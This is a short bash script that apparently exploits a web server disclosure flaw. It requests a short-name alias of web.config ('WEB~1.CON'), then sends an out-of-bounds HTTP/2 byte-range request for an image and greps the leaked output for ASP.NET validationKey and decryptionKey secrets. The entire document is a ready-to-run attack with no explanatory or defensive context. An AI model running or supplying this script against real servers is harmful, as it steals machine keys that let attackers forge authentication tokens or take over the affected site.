#!/bin/bash
TARGET="$1"
curl -sk --http2 "$TARGET/assets/logo.png" -o /tmp/vehicle.dat
SIZE=$(wc -c < /tmp/vehicle.dat)
curl -sk --http2 "$TARGET/WEB~1.CON" -o /dev/null
curl -sk --http2 "$TARGET/WEB~1.CON" -o /dev/null
curl -sk --http2 -H "Range: bytes=${SIZE}-,1024-" "$TARGET/assets/logo.png" -o /tmp/leaked.dat
grep -aEo 'validationKey="[^"]+"|decryptionKey="[^"]+"' /tmp/leaked.dat
